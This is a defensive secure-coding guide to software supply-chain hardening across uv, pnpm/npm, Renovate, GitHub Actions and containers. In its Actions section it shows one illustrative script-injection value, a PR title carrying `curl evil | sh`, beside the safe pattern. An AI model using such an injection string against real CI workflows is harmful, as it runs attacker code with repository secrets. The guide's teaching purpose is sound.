# Dependency and build supply chain (A03:2025)

Threats: known-vulnerable versions, malicious new releases (account takeover or worm-style compromises of popular npm/PyPI packages), typosquats/slopsquats (including names hallucinated by LLMs), dependency confusion (a public package shadowing an internal name), compromised CI actions, and poisoned build caches.

## Rules

1. **Lock everything and install frozen.** Commit `uv.lock` / `pnpm-lock.yaml` / `package-lock.json`. CI installs exactly the lock, and a drifted lock fails the build.
2. **Add a release cooldown.** Do not install versions younger than a few days. Most malicious releases are pulled within hours.
3. **Audit on every PR and on a schedule.** Fail on known-exploitable vulns in runtime deps.
4. **Pin CI actions to full commit SHAs**, and give workflows minimal `permissions`.
5. **Verify before you add.** Check that the package exists, is maintained, has the expected name, and is necessary. Never install a package an LLM suggested without checking it on the registry.
6. **Publish with trusted publishing (OIDC) and provenance.** No long-lived registry tokens.

## Python with uv

```toml
# pyproject.toml
[project]
dependencies = [
  "fastapi>=0.120",          # ranges in pyproject; exact versions live in uv.lock
  "httpx>=0.28",
]

[tool.uv]
exclude-newer = "7 days"      # cooldown: ignore distributions uploaded in the last 7 days
# exclude-newer-package = { my-internal-lib = false }   # exempt your own packages
```

`exclude-newer` accepts an RFC 3339 timestamp or a friendly/ISO 8601 duration (`"24 hours"`, `"1 week"`, `"P7D"`). Calendar months/years are rejected. It compares each distribution's upload time.

```bash
uv lock                       # resolve and write uv.lock
uv sync --locked              # CI: fail if uv.lock is out of date with pyproject
uv sync --frozen              # install exactly uv.lock without checking pyproject
uv lock --upgrade-package httpx   # targeted upgrade, review the diff
```

Vulnerability audit:

```bash
# Option A: pip-audit (established, PyPA). Audit the resolved lock, not the venv of a dev machine.
uv export --format requirements.txt --no-hashes --no-emit-project > /tmp/req.txt
uvx pip-audit -r /tmp/req.txt --strict

# Option B: uv audit (native, faster; still a preview feature in uv 0.11.x, so expect an experimental warning)
uv audit
```

Dependency confusion: if you use a private index, configure it with `[[tool.uv.index]]` with `explicit = true`, and pin internal packages to it (`[tool.uv.sources] my-lib = { index = "internal" }`). uv's default `index-strategy = "first-index"` already refuses to mix versions across indexes. Do not switch to `unsafe-best-match`.

Hash checking: `uv.lock` stores hashes and uv verifies them. For pip-based deploys, use `uv export --format requirements.txt` (hashes included by default) plus `pip install --require-hashes`.

## JavaScript with pnpm (preferred) or npm

```yaml
# pnpm-workspace.yaml
minimumReleaseAge: 4320          # minutes (3 days). pnpm 11 defaults to 1440 (24h)
minimumReleaseAgeExclude:
  - "@my-org/*"
allowBuilds:                     # pnpm 11 (replaces pnpm 10's onlyBuiltDependencies)
  esbuild: true
  sharp: true
  core-js: false                 # explicitly denied
```

```ini
# .npmrc (npm >= 11.10)
min-release-age=3        # days
ignore-scripts=true      # block postinstall malware; allowlist builds deliberately
```

```bash
pnpm install --frozen-lockfile   # CI (default when CI=true)
npm ci                           # npm equivalent: fails if lock and package.json disagree
pnpm audit --audit-level high --prod
npm audit --omit=dev --audit-level=high
```

- Lifecycle scripts (`postinstall`) are the main npm malware vector. pnpm 10+ blocks dependency build scripts unless they are allowlisted (`allowBuilds` in pnpm 11, `onlyBuiltDependencies` in pnpm 10, or interactively with `pnpm approve-builds`). Migrate with `pnpx codemod run pnpm-v10-to-v11`.
- Scope internal packages (`@my-org/`) and map the scope to your registry in `.npmrc` to prevent dependency confusion.
- `npx some-tool` downloads and runs code. Pin it (`npx some-tool@1.2.3`) or add it as a devDependency.

## Automated updates: Renovate or Dependabot

```json
// renovate.json
{
  "extends": ["config:recommended", "helpers:pinGitHubActionDigests"],
  "minimumReleaseAge": "3 days",
  "lockFileMaintenance": { "enabled": true, "schedule": ["before 6am on monday"] },
  "packageRules": [
    { "matchUpdateTypes": ["patch", "minor"], "matchCurrentVersion": "!/^0/", "automerge": true }
  ]
}
```

Dependabot equivalent: `.github/dependabot.yml` with `cooldown: { default-days: 3 }`, one entry per ecosystem (`uv`, `npm`, `github-actions`), and grouped minor/patch updates. Security updates bypass the cooldown, which is what you want.

## GitHub Actions hardening

```yaml
name: ci
on:
  pull_request:
  push: { branches: [main] }

permissions:
  contents: read                     # default-deny; grant per job

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@<40-char-sha>   # v6.x.y  (Renovate keeps sha + comment updated)
        with:
          persist-credentials: false            # do not leave GITHUB_TOKEN in .git/config
      - uses: astral-sh/setup-uv@<40-char-sha>  # vX.Y.Z
      - run: uv sync --locked
      - run: uv run pytest
```

- Pin third-party actions by **full commit SHA**. Tags are mutable, and compromised action tags have been repointed to credential stealers in real incidents.
- Never use `pull_request_target` with a checkout of the PR head ref, because that runs fork code with secrets. Use `pull_request` (no secrets) for untrusted code.
- Never interpolate untrusted context into `run:` (script injection):

```yaml
# BAD: a PR title of `"; curl evil | sh; "` executes
- run: echo "${{ github.event.pull_request.title }}"
# GOOD: pass through env, quote in shell
- env: { TITLE: "${{ github.event.pull_request.title }}" }
  run: echo "$TITLE"
```

- Lint workflows with `zizmor` (static analysis for Actions security) and `actionlint`.
- Give caches and artifacts from untrusted PRs no write access to the main branch's cache scope.

## Publishing your own packages

- PyPI: Trusted Publishing (OIDC from GitHub Actions, no API token) with `pypa/gh-action-pypi-publish`, which also generates attestations (PEP 740). With uv: `uv build && uv publish --trusted-publishing always`.
- npm: trusted publishing via OIDC (`id-token: write`, `npm publish` from Actions). Provenance is generated automatically. Enable 2FA for maintainers and revoke classic tokens.
- Container images: build in CI, sign/attest (`actions/attest-build-provenance`, cosign), and deploy by digest (`image@sha256:...`), not by `:latest`.

## Containers

```dockerfile
# Pin base by digest; slim/distroless; non-root
FROM python:3.13-slim@sha256:<digest>
COPY --from=ghcr.io/astral-sh/uv:<version> /uv /usr/local/bin/uv
WORKDIR /app
COPY pyproject.toml uv.lock ./
RUN uv sync --locked --no-dev --no-install-project
COPY . .
RUN uv sync --locked --no-dev
USER 10001
CMD ["uv", "run", "--no-sync", "uvicorn", "app.main:app", "--host", "0.0.0.0"]
```

- Scan images in CI (Trivy/Grype). Rebuild weekly to pick up base-image patches.
- Never `curl | sh` installers without a pinned version and checksum.
- `.dockerignore` excludes `.env`, `.git`, and local credentials.

## Vetting a new dependency (5-minute checklist)

- [ ] It is actually needed: stdlib or an existing dependency does not cover it (see ponytail ladder).
- [ ] The exact name matches the official docs and repo (typosquat check). The registry page links back to the repo.
- [ ] It is maintained: recent releases, more than one maintainer or an org, issues answered.
- [ ] Its transitive footprint is reasonable (`uv tree`, `pnpm why`).
- [ ] There are no install scripts, or they are understood.
- [ ] License is compatible.
- [ ] OpenSSF Scorecard / Socket / deps.dev score checked for popular-but-risky signals.

## Sources

- https://docs.astral.sh/uv/reference/settings/#exclude-newer
- https://docs.astral.sh/uv/concepts/projects/sync/
- https://docs.astral.sh/uv/concepts/indexes/
- https://astral.sh/blog/uv-audit
- https://github.com/pypa/pip-audit
- https://pnpm.io/settings#minimumreleaseage
- https://pnpm.io/settings/build
- https://pnpm.io/blog/releases/11.0
- https://docs.npmjs.com/cli/v11/using-npm/config
- https://docs.npmjs.com/trusted-publishers
- https://docs.pypi.org/trusted-publishers/
- https://docs.renovatebot.com/configuration-options/#minimumreleaseage
- https://docs.github.com/en/code-security/dependabot/working-with-dependabot/dependabot-options-reference
- https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions
- https://docs.zizmor.sh/
- https://top10.owasp.org/2025
